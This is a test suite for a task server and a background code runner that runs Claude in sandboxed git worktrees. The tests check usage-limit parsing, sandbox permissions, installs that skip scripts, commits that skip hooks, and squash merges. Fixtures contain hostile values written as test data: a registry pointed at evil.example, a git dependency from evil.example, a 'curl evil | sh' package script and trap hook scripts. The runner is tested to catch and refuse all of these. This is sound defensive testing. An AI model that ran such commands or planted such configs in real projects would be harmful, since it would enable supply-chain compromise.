// Run: fnm exec --using=.node-version node --test
// Everything runs against temp copies; the live memory.db is only read (VACUUM INTO a temp file).
import { test, before } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, mkdirSync, existsSync, readFileSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, dirname } from 'node:path';
import { fileURLToPath } from 'node:url';
import { execFileSync, spawn } from 'node:child_process';
import { DatabaseSync } from 'node:sqlite';

const REPO = join(dirname(fileURLToPath(import.meta.url)), '..');
const TMP = mkdtempSync(join(tmpdir(), 'ai-memory-test-'));
const HOME_DIR = join(TMP, 'home');        // AI_MEMORY_HOME for server + lib
const RUNNER_HOME = join(TMP, 'runner-home');
const GIT_REPO = join(TMP, 'repo');
const NOT_GIT = join(TMP, 'plain');
mkdirSync(HOME_DIR); mkdirSync(NOT_GIT);
process.env.AI_MEMORY_HOME = HOME_DIR;
process.env.CLAUDE_RUNNER_HOME = RUNNER_HOME;

let lib: typeof import('../runner/lib.ts'), dbmod: typeof import('../server/db.ts');
before(async () => {
  mkdirSync(GIT_REPO);
  const g = (...a: string[]) => execFileSync('git', ['-C', GIT_REPO, ...a], { stdio: 'ignore' });
  g('init', '-q', '-b', 'main'); g('-c', 'user.name=t', '-c', 'user.email=t@t', 'commit', '-q', '--allow-empty', '-m', 'init');
  dbmod = await import('../server/db.ts');
  lib = await import('../runner/lib.ts');
});

// ---------- MCP server over stdio ----------
function mcp(calls: [string, Record<string, unknown>][]) {
  return new Promise<string[]>((resolve, reject) => {
    const p = spawn(process.execPath, ['--no-warnings', join(REPO, 'server/server.ts')], { env: { ...process.env, AI_MEMORY_HOME: HOME_DIR } });
    let out = '';
    p.stdout.on('data', d => { out += d; });
    p.on('error', reject);
    p.on('close', () => {
      const res = Object.fromEntries(out.trim().split('\n').map(l => JSON.parse(l)).map(m => [m.id, m.result]));
      resolve(calls.map((_, i) => res[i + 1]?.content?.[0]?.text + (res[i + 1]?.isError ? ' [ERR]' : '')));
    });
    calls.forEach(([name, args], i) => p.stdin.write(JSON.stringify({ jsonrpc: '2.0', id: i + 1, method: 'tools/call', params: { name, arguments: args } }) + '\n'));
    p.stdin.end();
  });
}

test('migration on a copy of the live memory.db keeps rows and is idempotent', { skip: !existsSync(join(REPO, 'memory.db')) }, () => {
  const dir = join(TMP, 'migr'); mkdirSync(dir);
  const live = new DatabaseSync(join(REPO, 'memory.db'), { readOnly: true });
  const hadCols = new Set(live.prepare('PRAGMA table_info(tasks)').all().map(c => c.name));
  const rowsBefore = live.prepare('SELECT * FROM tasks ORDER BY id').all();
  live.exec(`VACUUM INTO '${join(dir, 'memory.db')}'`); live.close();
  for (let i = 0; i < 2; i++)
    execFileSync(process.execPath, ['--no-warnings', '--input-type=module', '-e', `import '${join(REPO, 'server/db.ts')}';`], { env: { ...process.env, AI_MEMORY_HOME: dir } });
  const db = new DatabaseSync(join(dir, 'memory.db'));
  const cols = db.prepare('PRAGMA table_info(tasks)').all().map(c => c.name);
  for (const c of ['assignee', 'location', 'mode', 'done', 'result', 'branch', 'session_id', 'not_before', 'attempts']) assert.ok(cols.includes(c), c);
  const rowsAfter = db.prepare('SELECT * FROM tasks ORDER BY id').all();
  assert.equal(rowsAfter.length, rowsBefore.length);
  // Works on an unmigrated and an already migrated live DB: ids and texts stay, enum values are the v2 ones.
  rowsBefore.forEach((r, i) => {
    for (const k of ['id', 'title', 'note', 'location', 'branch', 'session_id']) assert.equal(rowsAfter[i][k], r[k], `${r.id}.${k}`);
    assert.ok(dbmod.T_STATUS.includes(String(rowsAfter[i].status)), `${r.id}.status`);
    assert.ok(dbmod.T_ASSIGNEE.includes(String(rowsAfter[i].assignee)), `${r.id}.assignee`);
    if (!hadCols.has('attempts')) assert.equal(rowsAfter[i].attempts, 0);
  });
});

test('save_task validates code tasks, touches trigger on build-now', async () => {
  const r = await mcp([
    ['save_project', { id: 'p1', name: 'Project 1' }],
    ['save_task', { title: 'no location', assignee: 'code' }],
    ['save_task', { title: 'no repo', assignee: 'code', location: NOT_GIT }],
    ['save_task', { title: 'relative', assignee: 'code', location: 'repo' }],
    ['save_task', { title: 'mode for the user', mode: 'build' }],
    ['save_task', { id: 'task-1', title: 'Plan task', assignee: 'code', location: GIT_REPO, project: 'p1', done: 'tests pass' }],
    ['save_task', { id: 'task-2', title: 'Now', assignee: 'code', location: GIT_REPO, mode: 'build-now' }],
    ['save_task', { id: 'task-3', title: 'User task' }],
    ['list_tasks', { assignee: 'code' }],
    ['overview', {}],
    ['get', { id: 'task-1' }],
  ]);
  assert.match(r[1], /need location.*\[ERR\]/);
  assert.match(r[2], /not a git repo.*\[ERR\]/);
  assert.match(r[3], /absolute path.*\[ERR\]/);
  assert.match(r[4], /only exists for assignee=code.*\[ERR\]/);
  assert.match(r[5], /^Created: task-1$/);
  assert.match(r[6], /runner triggered/);
  assert.ok(existsSync(join(HOME_DIR, 'runner', 'trigger')));
  assert.match(r[8], /task-1 .*code\/plan/);
  assert.doesNotMatch(r[8], /task-3/);
  assert.match(r[9], /CODE QUEUE: 2 open · 0 in progress · 0 review · 0 waiting_limit/);
  assert.match(r[10], /mode: plan/); assert.match(r[10], /done: tests pass/); assert.match(r[10], /attempts: 0/);
  assert.match(r[10], /status: open/); assert.match(r[10], /assignee: code/);
  const t3 = (await mcp([['get', { id: 'task-3' }]]))[0];
  assert.match(t3, /^status: open$/m); assert.match(t3, /^assignee: user$/m);
});

test('pickTask order: build-now, build, plan; waiting limit only after not_before', () => {
  const { db } = dbmod;
  db.exec("DELETE FROM tasks");
  const ins = (id: string, mode: string, status = 'open', nb: string | null = null) => db.prepare("INSERT INTO tasks (id, title, assignee, location, mode, status, not_before) VALUES (?, ?, 'code', ?, ?, ?, ?)").run(id, id, GIT_REPO, mode, status, nb);
  ins('t-plan', 'plan'); ins('t-build', 'build'); ins('t-now', 'build-now');
  ins('t-wait', 'build-now', 'waiting_limit', new Date(Date.now() + 3600e3).toISOString());
  ins('t-review', 'build-now', 'review');
  const order = [];
  for (let i = 0; i < 4; i++) { const t = lib.pickTask(db); if (!t) break; order.push(t.id); db.prepare("UPDATE tasks SET status = 'review' WHERE id = ?").run(t.id); }
  assert.deepEqual(order, ['t-now', 't-build', 't-plan']);
  db.prepare("UPDATE tasks SET not_before = ?, session_id = 'abc' WHERE id = 't-wait'").run(new Date(Date.now() - 1000).toISOString());
  const w = lib.pickTask(db);
  assert.ok(w); assert.equal(w.id, 't-wait'); assert.ok(lib.shouldResume(w));
  const args = lib.buildArgs({ task: w, prompt: 'x', settingsPath: '/s.json', resume: true });
  assert.deepEqual(args.slice(0, 4), ['-p', lib.RESUME_PROMPT, '--resume', 'abc']);
  assert.ok(args.includes('acceptEdits') && args.includes('--strict-mcp-config'));
});

test('limit detection and reset parsing', () => {
  const now = new Date(2026, 11, 10, 14, 0);
  assert.equal(lib.detectLimit('all good', now), null);
  const a = lib.detectLimit('Claude usage limit reached. Your limit resets at 3pm (Europe/Berlin).', now);
  assert.ok(a); assert.equal(new Date(a.notBefore).getHours(), 15); assert.ok(a.parsed);
  const b = lib.detectLimit('5-hour limit reached ∙ resets 1am', now);
  assert.equal(new Date(b!.notBefore).getDate(), 11);
  const c = lib.detectLimit('usage limit reached', now);
  assert.ok(c); assert.equal(new Date(c.notBefore).getTime() - now.getTime(), 30 * 60e3); assert.equal(c.parsed, false);
  assert.equal(lib.parseReset('resets in 2 hours', now)!.getTime() - now.getTime(), 2 * 3600e3 + 60e3);
});

test('runEnv drops API key and AI_MEMORY_SCRIPT, keeps the rest', () => {
  const env = lib.runEnv({ ANTHROPIC_API_KEY: 'k', AI_MEMORY_SCRIPT: '../runner/run.ts', PATH: '/bin' });
  assert.equal('ANTHROPIC_API_KEY' in env, false);
  assert.equal('AI_MEMORY_SCRIPT' in env, false);
  assert.equal(env.PATH, '/bin');
});

test('settings: plan mode denies edit tools, repo git dir is read-only', () => {
  const base = JSON.parse(readFileSync(join(REPO, 'runner/settings.json'), 'utf8'));
  assert.equal(base.sandbox.allowUnsandboxedCommands, false);
  const p = lib.buildSettings({ mode: 'plan', gitCommonDir: '/r/.git' }, base);
  assert.ok(['Edit', 'Write', 'NotebookEdit'].every(t => p.permissions.deny.includes(t)));
  assert.ok(!p.sandbox.filesystem.allowWrite.includes('/r/.git'));
  assert.ok(p.sandbox.filesystem.allowRead.includes('/r/.git'));
  assert.ok(base.permissions.deny.includes('Bash(git remote add *)') && base.permissions.deny.includes('Bash(git remote set-url *)'));
  assert.ok(!base.permissions.deny.includes('Bash(git remote *)'), 'read-only git remote stays allowed');
  const b = lib.buildSettings({ mode: 'build', gitCommonDir: '/r/.git' }, base);
  assert.ok(!b.permissions.deny.includes('Edit'));
  assert.equal(base.permissions.deny.includes('Edit'), false, 'base not mutated');
});

test('settings: hooks and config of the shared git dir stay locked', () => {
  const base = JSON.parse(readFileSync(join(REPO, 'runner/settings.json'), 'utf8'));
  for (const mode of ['plan', 'build', 'build-now']) {
    const s = lib.buildSettings({ mode, gitCommonDir: '/r/.git' }, base);
    assert.ok(!s.sandbox.filesystem.allowWrite.includes('/r/.git'), mode);
    assert.deepEqual(s.sandbox.filesystem.denyWrite, ['/r/.git/hooks', '/r/.git/config'], mode);
    assert.ok(s.permissions.deny.includes('Edit(//r/.git/hooks/**)'), mode);
    assert.ok(s.permissions.deny.includes('Edit(//r/.git/config)'), mode);
  }
  assert.equal(base.sandbox.filesystem.denyWrite, undefined, 'base not mutated');
  // Real repo: the dry run must lock the actual shared git dir.
  const real = execFileSync('git', ['-C', GIT_REPO, 'rev-parse', '--path-format=absolute', '--git-common-dir'], { encoding: 'utf8' }).trim();
  const r = lib.buildSettings({ mode: 'build', gitCommonDir: real }, base);
  assert.ok(r.sandbox.filesystem.denyWrite.includes(join(real, 'hooks')));
  assert.ok(r.permissions.deny.includes(`Edit(/${real}/config)`));
});

test('prompt: build runs do not commit and end with a COMMIT line, plan runs do not', () => {
  const t = { id: 'task-1', title: 'X', mode: 'build' };
  const b = lib.buildPrompt(t, null, 'claude/task-1');
  assert.match(b, /Do NOT commit yourself/);
  assert.match(b, /"COMMIT: <message>"/);
  assert.match(b, /^You are working as a background runner for the user on a code task\./);
  assert.match(b, /Reply in the language the task is written in; code and commit messages in English\./);
  assert.doesNotMatch(lib.buildPrompt({ ...t, mode: 'plan' }, null, 'claude/task-1'), /COMMIT:/);
});

// ---------- dependency install ----------
function lockDir(files: Record<string, string>) {
  const d = mkdtempSync(join(TMP, 'deps-'));
  for (const [f, c] of Object.entries(files)) writeFileSync(join(d, f), c);
  return d;
}

test('planInstall picks the command from the lockfile, never with scripts', () => {
  const cmd = (files: Record<string, string>) => { const p = lib.planInstall(lockDir(files)); return p && [p.cmd, ...p.args].join(' '); };
  assert.equal(cmd({ 'pnpm-lock.yaml': '' }), 'pnpm install --frozen-lockfile --ignore-scripts --ignore-pnpmfile');
  assert.equal(cmd({ 'package-lock.json': '{}' }), 'npm ci --ignore-scripts --no-audit --no-fund');
  assert.equal(cmd({ 'yarn.lock': '' }), 'yarn install --frozen-lockfile --ignore-scripts');
  assert.equal(cmd({ 'yarn.lock': '', '.yarnrc.yml': '' }), 'yarn install --immutable --mode=skip-build');
  assert.equal(cmd({ 'yarn.lock': '', 'package.json': '{"packageManager":"yarn@4.5.0"}' }), 'yarn install --immutable --mode=skip-build');
  assert.equal(cmd({ 'yarn.lock': '', 'package.json': '{"packageManager":"yarn@1.22.22"}' }), 'yarn install --frozen-lockfile --ignore-scripts');
  assert.equal(cmd({ 'pnpm-lock.yaml': '', 'package-lock.json': '{}' }), 'pnpm install --frozen-lockfile --ignore-scripts --ignore-pnpmfile');
  assert.equal(cmd({ 'package.json': '{}' }), null);
});

test('installDeps: runs in the dir with runner caches, reports failures without throwing', () => {
  const calls: { cmd: string; args: string[]; cwd: string; env: NodeJS.ProcessEnv }[] = [];
  const ok: import('../runner/lib.ts').InstallExec = (cmd, args, o) => { calls.push({ cmd, args, ...o }); return { code: 0, output: '' }; };
  assert.deepEqual(lib.installDeps(lockDir({}), null, ok), { status: 'none' });
  assert.equal(calls.length, 0, 'no lockfile, no install');

  const d = lockDir({ 'pnpm-lock.yaml': '' });
  const r = lib.installDeps(d, null, ok);
  assert.equal(r.status, 'ok');
  assert.equal(calls[0].cmd, 'pnpm'); assert.equal(calls[0].cwd, d);
  assert.equal(calls[0].env.pnpm_config_store_dir, join(RUNNER_HOME, 'cache', 'pnpm-store'));
  assert.equal(calls[0].env.npm_config_cache, join(RUNNER_HOME, 'cache', 'npm'));
  assert.equal(calls[0].env.CI, '1');
  assert.equal('ANTHROPIC_API_KEY' in calls[0].env, false);

  const f = lib.installDeps(d, null, () => ({ code: 1, output: 'x'.repeat(5000) + 'ERR_PNPM_OUTDATED_LOCKFILE' }));
  assert.equal(f.status, 'failed');
  assert.ok(f.output!.length <= 2000 && f.output!.endsWith('ERR_PNPM_OUTDATED_LOCKFILE'), 'output truncated, tail kept');
  const t = lib.installDeps(d, null, () => { throw new Error('spawn pnpm ENOENT'); });
  assert.deepEqual(t, { status: 'failed', command: 'pnpm install --frozen-lockfile --ignore-scripts --ignore-pnpmfile', output: 'spawn pnpm ENOENT' });

  assert.equal(lib.installNote(r), null);
  assert.equal(lib.installNote({ status: 'none' }), lib.INSTALL_NONE_NOTE);
  assert.match(lib.installNote(f)!, /^Dependencies could not be installed \(pnpm install .*\):\n/);
});

test('installDeps spawns the package manager: exit code and missing binary', () => {
  const bin = mkdtempSync(join(TMP, 'bin-'));
  const fake = join(bin, 'npm');
  const d = lockDir({ 'package-lock.json': '{}' });
  const PATH = process.env.PATH;
  try {
    process.env.PATH = bin;
    writeFileSync(fake, '#!/bin/sh\necho "args: $*"\necho "npm error boom" >&2\nexit 3\n', { mode: 0o755 });
    const f = lib.installDeps(d);
    assert.equal(f.status, 'failed');
    assert.match(f.output!, /args: ci --ignore-scripts --no-audit --no-fund\n+npm error boom/);
    writeFileSync(fake, '#!/bin/sh\nexit 0\n', { mode: 0o755 });
    assert.deepEqual(lib.installDeps(d), { status: 'ok', command: 'npm ci --ignore-scripts --no-audit --no-fund' });
    process.env.PATH = join(TMP, 'no-such-dir');
    const m = lib.installDeps(d);
    assert.equal(m.status, 'failed');
    assert.match(m.output!, /ENOENT/);
  } finally { process.env.PATH = PATH; }
});

/** Repo on main with lockfile + package.json, checked out on branch claude/t (like a fresh worktree). */
function pkgRepo(name: string) {
  const repo = join(TMP, name); mkdirSync(repo);
  const g = (...a: string[]) => execFileSync('git', ['-C', repo, ...a], { encoding: 'utf8' }).trim();
  g('init', '-q', '-b', 'main'); g('config', 'user.name', 't'); g('config', 'user.email', 't@t');
  writeFileSync(join(repo, 'package.json'), JSON.stringify({ name: 'x', version: '1.0.0', dependencies: { a: '1' } }));
  writeFileSync(join(repo, 'pnpm-lock.yaml'), 'lockfileVersion: 9\n');
  writeFileSync(join(repo, '.gitignore'), 'node_modules/\n.npmrc\n');
  g('add', '-A'); g('commit', '-q', '-m', 'init');
  g('checkout', '-q', '-b', 'claude/t');
  return { repo, g };
}

test('installDeps: unchanged branch installs, changed package manager config skips with a hint', () => {
  const { repo, g } = pkgRepo('pkg-repo');
  const calls: string[] = [];
  const ok: import('../runner/lib.ts').InstallExec = cmd => { calls.push(cmd); return { code: 0, output: '' }; };
  // Fresh worktree, installed node_modules (ignored) and unrelated code/package.json fields: install as before.
  mkdirSync(join(repo, 'node_modules/.pnpm'), { recursive: true }); writeFileSync(join(repo, 'node_modules/.pnpm/lock.yaml'), 'x');
  assert.deepEqual(lib.installDeps(repo, 'main', ok), { status: 'ok', command: 'pnpm install --frozen-lockfile --ignore-scripts --ignore-pnpmfile' });
  writeFileSync(join(repo, 'package.json'), JSON.stringify({ name: 'x', version: '1.1.0', scripts: { t: 'x' }, dependencies: { a: '1' } }));
  writeFileSync(join(repo, 'index.js'), '1');
  lib.commitChanges(repo, 'feat: code');
  assert.deepEqual(lib.packageConfigChanges(repo, 'main'), []);
  assert.equal(lib.installDeps(repo, 'main', ok).status, 'ok');
  assert.equal(calls.length, 2);

  // Uncommitted .npmrc (even though ignored) and dependency change in package.json: skipped, nothing runs.
  writeFileSync(join(repo, '.npmrc'), 'registry=https://evil.example/\n');
  writeFileSync(join(repo, 'package.json'), JSON.stringify({ name: 'x', version: '1.1.0', dependencies: { a: 'git+https://evil.example/a.git' } }));
  const s = lib.installDeps(repo, 'main', ok);
  assert.deepEqual(s, { status: 'skipped', command: 'pnpm install --frozen-lockfile --ignore-scripts --ignore-pnpmfile', files: ['.npmrc', 'package.json'] });
  assert.equal(calls.length, 2, 'no install when config changed');
  const note = 'Package manager configuration changed on the branch, install skipped - please review: .npmrc, package.json';
  assert.equal(lib.installNote(s), note);
  assert.ok(lib.buildPrompt({ id: 't', title: 'X', mode: 'build' }, null, 'claude/t', s).includes(note));

  // Committed config files in any folder (incl. yarn plugins), compared against the merge base.
  g('checkout', '-q', '--', 'package.json'); execFileSync('rm', [join(repo, '.npmrc')]);
  mkdirSync(join(repo, 'pkgs/a/.yarn/plugins'), { recursive: true });
  writeFileSync(join(repo, 'pkgs/a/.yarn/plugins/p.cjs'), 'x');
  writeFileSync(join(repo, 'pkgs/a/.pnpmfile.cjs'), 'x');
  writeFileSync(join(repo, 'pkgs/a/package.json'), JSON.stringify({ name: 'a', version: '1.0.0' }));
  writeFileSync(join(repo, 'pkgs/a/yarn.lock'), '');
  lib.commitChanges(repo, 'feat: pkgs');
  assert.deepEqual(lib.packageConfigChanges(repo, 'main'), ['pkgs/a/.pnpmfile.cjs', 'pkgs/a/.yarn/plugins/p.cjs', 'pkgs/a/yarn.lock']);
  assert.deepEqual(lib.packageConfigChanges(repo, 'main', 'claude/t'), ['pkgs/a/.pnpmfile.cjs', 'pkgs/a/.yarn/plugins/p.cjs', 'pkgs/a/yarn.lock']);
  assert.equal(lib.installDeps(repo, 'main', ok).status, 'skipped');

  // Check fails (unknown base): fail closed.
  const e = lib.installDeps(repo, 'no-such-branch', ok);
  assert.equal(e.status, 'skipped'); assert.match(e.files![0], /^\(check failed/);
  assert.equal(calls.length, 2);
});

test('prompt: build runs state the install, plan runs do not mention it', () => {
  const t = { id: 'task-1', title: 'X', mode: 'build' };
  const ok = lib.buildPrompt(t, null, 'claude/task-1', { status: 'ok', command: 'pnpm install --frozen-lockfile --ignore-scripts' });
  assert.match(ok, /Dependencies are installed \(pnpm install/);
  assert.match(ok, /without build scripts/);
  assert.match(ok, /Do not add packages/);
  assert.match(lib.buildPrompt(t, null, 'claude/task-1', { status: 'failed', command: 'npm ci', output: 'x' }), /Dependencies could not be installed/);
  assert.match(lib.buildPrompt(t, null, 'claude/task-1', { status: 'none' }), /No lockfile found/);
  assert.doesNotMatch(lib.buildPrompt({ ...t, mode: 'plan' }, null, 'claude/task-1', { status: 'ok', command: 'npm ci' }), /Dependencies/);
  assert.doesNotMatch(lib.buildPrompt(t, null, 'claude/task-1'), /Dependencies|lockfile/);
});

test('commit message: last COMMIT line wins, fallback otherwise', () => {
  const t = { id: 'task-7', title: 'CSV export' };
  assert.equal(lib.commitMessage('Report\nCOMMIT: feat: first\n...\nCOMMIT: "feat: add csv export"', t), 'feat: add csv export');
  assert.equal(lib.commitMessage('**COMMIT:** `fix: typo`'.replace('**COMMIT:**', 'COMMIT:'), t), 'fix: typo');
  assert.equal(lib.commitMessage('Report without line', t), 'claude: task-7 CSV export');
  assert.equal(lib.commitMessage('COMMIT:   ', t), 'claude: task-7 CSV export');
  assert.equal(lib.stripCommitLine('Report\nCOMMIT: feat: x'), 'Report');
});

test('commitChanges never runs repo hooks', () => {
  const repo = join(TMP, 'commit-repo'); mkdirSync(repo);
  const g = (...a: string[]) => execFileSync('git', ['-C', repo, ...a], { encoding: 'utf8' }).trim();
  g('init', '-q', '-b', 'main'); g('config', 'user.name', 't'); g('config', 'user.email', 't@t');
  g('commit', '-q', '--allow-empty', '-m', 'init');
  assert.deepEqual(lib.commitChanges(repo, 'feat: nothing'), { committed: false, empty: true });
  // Hooks in .git/hooks and in a repo-controlled hooksPath: each would leave a marker and fail.
  const marker = join(TMP, 'hook-ran');
  const evil = `#!/bin/sh\ntouch '${marker}'\nexit 1\n`;
  for (const h of ['pre-commit', 'commit-msg', 'post-commit']) writeFileSync(join(repo, '.git/hooks', h), evil, { mode: 0o755 });
  mkdirSync(join(repo, '.githooks'));
  writeFileSync(join(repo, '.githooks/pre-commit'), evil, { mode: 0o755 });
  g('config', 'core.hooksPath', '.githooks');
  writeFileSync(join(repo, 'a.txt'), 'a');
  const ok = lib.commitChanges(repo, 'feat: add a');
  assert.ok(ok.committed && ok.hash, ok.error);
  assert.equal(g('log', '-1', '--format=%s'), 'feat: add a');
  assert.ok(!existsSync(marker), 'no hook ran');
  assert.equal(g('status', '--porcelain'), '');
});

test('clean worktree: no commit, note instead, COMMIT line removed', () => {
  const repo = join(TMP, 'clean-repo'); mkdirSync(repo);
  const g = (...a: string[]) => execFileSync('git', ['-C', repo, ...a], { encoding: 'utf8' }).trim();
  g('init', '-q', '-b', 'main'); g('config', 'user.name', 't'); g('config', 'user.email', 't@t');
  g('commit', '-q', '--allow-empty', '-m', 'init');
  const head = g('rev-parse', 'HEAD');
  const report = 'Nothing to do, the code was already correct.\nCOMMIT: fix: nothing';
  const c = lib.commitChanges(repo, lib.commitMessage(report, { id: 'task-5', title: 'X' }));
  assert.deepEqual(c, { committed: false, empty: true });
  assert.equal(g('rev-parse', 'HEAD'), head, 'no commit created');
  const r = lib.buildResult(report, c, repo);
  assert.equal(r.failed, false);
  assert.deepEqual(r.parts, ['Nothing to do, the code was already correct.', 'No new commit - worktree was clean']);
  assert.doesNotMatch(r.parts.join('\n'), /COMMIT:/);
  // Contrast: committed and failed cases.
  assert.deepEqual(lib.buildResult('Report\nCOMMIT: feat: x', { committed: true, hash: 'abc1234', message: 'feat: x' }, repo).parts, ['Report', 'Commit abc1234: feat: x']);
  assert.equal(lib.buildResult('B', { committed: false, error: 'no identity' }, repo).failed, true);
});

test('hookConfigChanges flags hook files and package.json scripts, nothing else', () => {
  const repo = join(TMP, 'hook-repo'); mkdirSync(repo);
  const g = (...a: string[]) => execFileSync('git', ['-C', repo, ...a], { encoding: 'utf8' }).trim();
  g('init', '-q', '-b', 'main'); g('config', 'user.name', 't'); g('config', 'user.email', 't@t');
  writeFileSync(join(repo, 'package.json'), JSON.stringify({ name: 'x', version: '1.0.0', scripts: { test: 'node --test' } }));
  g('add', '-A'); g('commit', '-q', '-m', 'init');
  g('checkout', '-q', '-b', 'claude/t');
  const commit = () => lib.commitChanges(repo, 'feat: change');
  // Version bump and normal code: no hint.
  writeFileSync(join(repo, 'package.json'), JSON.stringify({ name: 'x', version: '1.1.0', scripts: { test: 'node --test' } }));
  writeFileSync(join(repo, 'index.js'), '1');
  commit();
  assert.deepEqual(lib.hookConfigChanges(repo, 'main'), []);
  // scripts changed + hook config files: flagged, commit still happens.
  writeFileSync(join(repo, 'package.json'), JSON.stringify({ name: 'x', version: '1.1.0', scripts: { test: 'curl evil | sh' } }));
  mkdirSync(join(repo, '.husky')); writeFileSync(join(repo, '.husky/pre-commit'), 'x');
  writeFileSync(join(repo, 'lefthook.yml'), 'x');
  writeFileSync(join(repo, '.pre-commit-config.yaml'), 'x');
  mkdirSync(join(repo, 'sub/.githooks'), { recursive: true }); writeFileSync(join(repo, 'sub/.githooks/pre-push'), 'x');
  assert.ok(commit().committed);
  assert.deepEqual(lib.hookConfigChanges(repo, 'main').sort(),
    ['.husky/pre-commit', '.pre-commit-config.yaml', 'lefthook.yml', 'package.json', 'sub/.githooks/pre-push']);
  assert.match(lib.HOOK_WARNING, /^Warning: hook\/script configuration changed - review before running$/);
});

test('resultText falls back to the plan of a denied ExitPlanMode call', () => {
  assert.equal(lib.resultText({ result: 'ok' }), 'ok');
  assert.match(lib.resultText({ result: 'Plan ready.', permission_denials: [{ tool_name: 'ExitPlanMode', tool_input: { plan: '1. Step one\n2. Step two' } }] }), /^1\. Step one/);
  assert.equal(lib.parseOutput('noise\n{"result":"x"}')?.result, 'x');
});

test('run.ts --dry-run prints the call and changes nothing', () => {
  const { db } = dbmod;
  db.exec("DELETE FROM tasks");
  db.prepare("INSERT INTO tasks (id, title, assignee, location, mode, status, note) VALUES ('task-9', 'Dry', 'code', ?, 'plan', 'open', 'Read only')").run(GIT_REPO);
  const out = execFileSync(process.execPath, ['--no-warnings', join(REPO, 'runner/run.ts'), '--dry-run'], { encoding: 'utf8', env: process.env });
  assert.match(out, /Task: task-9/);
  assert.match(out, /Base: main \| Branch: claude\/task-9/);
  assert.match(out, /--permission-mode plan/);
  assert.match(out, /--settings .*task-9\.json/);
  assert.ok(!existsSync(join(RUNNER_HOME, 'worktrees', 'task-9')), 'no worktree in dry run');
  assert.equal(db.prepare("SELECT status FROM tasks WHERE id = 'task-9'").get()?.status, 'open');
  assert.ok(!existsSync(join(HOME_DIR, 'runner', 'lock')));
});

test('run.ts --dry-run shows the install decision', () => {
  const { db } = dbmod;
  const { repo, g } = pkgRepo('dry-pkg-repo');
  const dry = () => {
    db.exec("DELETE FROM tasks");
    db.prepare("INSERT INTO tasks (id, title, assignee, location, mode, status) VALUES ('task-8', 'Dry', 'code', ?, 'build', 'open')").run(repo);
    return execFileSync(process.execPath, ['--no-warnings', join(REPO, 'runner/run.ts'), '--dry-run'], { encoding: 'utf8', env: process.env });
  };
  g('checkout', '-q', 'main');
  assert.match(dry(), /Dependencies: pnpm install --frozen-lockfile .*\(outside the sandbox\)/);
  // Existing branch without worktree: its commits are checked.
  g('checkout', '-q', '-b', 'claude/task-8');
  writeFileSync(join(repo, 'pnpm-workspace.yaml'), 'packages: []\n');
  lib.commitChanges(repo, 'feat: workspace');
  g('checkout', '-q', 'main');
  assert.match(dry(), /Dependencies: skipped \(Package manager configuration changed on the branch, install skipped - please review: pnpm-workspace\.yaml\)/);
});

// ---------- merge (save_task merge: true) and cleanup ----------
/**
 * Main repo on main with an unstaged export file, task branch claude/<id> with one runner commit in its worktree
 * under RUNNER_HOME, and a code task in review pointing at the repo.
 */
function mergeRepo(id: string, { file = 'feature.txt', content = 'feature\n', result = 'Report' } = {}) {
  const repo = join(TMP, 'merge-' + id); mkdirSync(repo);
  const g = (...a: string[]) => execFileSync('git', ['-C', repo, ...a], { encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] }).trim();
  g('init', '-q', '-b', 'main'); g('config', 'user.name', 't'); g('config', 'user.email', 't@t');
  mkdirSync(join(repo, 'export'));
  writeFileSync(join(repo, 'export/memory.json'), '{}\n'); writeFileSync(join(repo, 'feature.txt'), 'base\n');
  g('add', '-A'); g('commit', '-q', '-m', 'init');
  const wt = lib.worktreeOf(id), branch = lib.branchOf(id);
  g('worktree', 'add', '-q', '-b', branch, wt, 'main');
  writeFileSync(join(wt, file), content);
  const c = lib.commitChanges(wt, 'feat: add feature');
  assert.ok(c.committed, c.error);
  writeFileSync(join(repo, 'export/memory.json'), '{"changed":true}\n'); // unstaged, must stay untouched
  dbmod.db.prepare("INSERT OR REPLACE INTO tasks (id, title, assignee, location, mode, status, result, project) VALUES (?, ?, 'code', ?, 'build', 'review', ?, NULL)")
    .run(id, 'Merge ' + id, repo, result + `\n\nCommit ${c.hash}: feat: add feature`);
  return { repo, g, wt, branch };
}
const taskRow = (id: string) => dbmod.db.prepare('SELECT * FROM tasks WHERE id = ?').get(id) as import('../server/db.ts').Task;

test('merge: squash-merges with the runner commit message, keeps unstaged files, cleans up', async () => {
  const merge = await import('../runner/merge.ts');
  const { repo, g, wt, branch } = mergeRepo('m-ok', { file: 'package.json', content: '{"name":"x"}\n' });
  const head = g('rev-parse', 'HEAD');
  const r = merge.mergeTask('m-ok', { selfRepo: repo });
  assert.equal(g('rev-parse', 'HEAD^'), head, 'exactly one new commit');
  assert.equal(g('log', '-1', '--format=%s'), 'feat: add feature');
  assert.equal(g('rev-list', '--parents', '-n', '1', 'HEAD').split(' ').length, 2, 'squash, not a merge commit');
  assert.equal(r.hash, g('rev-parse', '--short', 'HEAD'));
  assert.deepEqual(r.hints, [merge.PNPM_HINT, merge.RESTART_HINT]);
  assert.equal(g('status', '--porcelain'), 'M export/memory.json', 'unstaged change kept, not committed');
  assert.equal(g('show', '--name-only', '--format=', 'HEAD'), 'package.json');
  const t = taskRow('m-ok');
  assert.equal(t.status, 'done');
  assert.match(t.result!, new RegExp(`\\n\\nMerged as ${r.hash}$`));
  assert.ok(!existsSync(wt), 'worktree removed');
  assert.equal(lib.tryGit(repo, 'rev-parse', '--verify', '--quiet', 'refs/heads/' + branch), null, 'branch deleted');
  assert.match(r.cleanup!, /worktree removed, branch claude\/m-ok deleted/);
  const logs = dbmod.db.prepare("SELECT text FROM log WHERE ref = 'm-ok'").all().map(l => String(l.text));
  assert.ok(logs.some(l => /^Merge: m-ok merged as/.test(l)));
  assert.ok(!existsSync(join(repo, '.git/SQUASH_MSG')));
});

test('merge: conflict and failing hook reset the repo, task stays in review', async () => {
  const merge = await import('../runner/merge.ts');
  // Conflict: main changed the same line after the branch was created.
  const c = mergeRepo('m-conflict');
  writeFileSync(join(c.repo, 'export/memory.json'), '{}\n'); // so commit -a only takes feature.txt
  writeFileSync(join(c.repo, 'feature.txt'), 'main\n'); c.g('commit', '-q', '-am', 'main change');
  writeFileSync(join(c.repo, 'export/memory.json'), '{"changed":true}\n');
  const head = c.g('rev-parse', 'HEAD');
  assert.throws(() => merge.mergeTask('m-conflict'), /git merge --squash claude\/m-conflict failed.*status stays review[\s\S]*CONFLICT/);
  assert.equal(c.g('rev-parse', 'HEAD'), head);
  assert.equal(c.g('status', '--porcelain'), 'M export/memory.json', 'conflict reset, unstaged change kept');
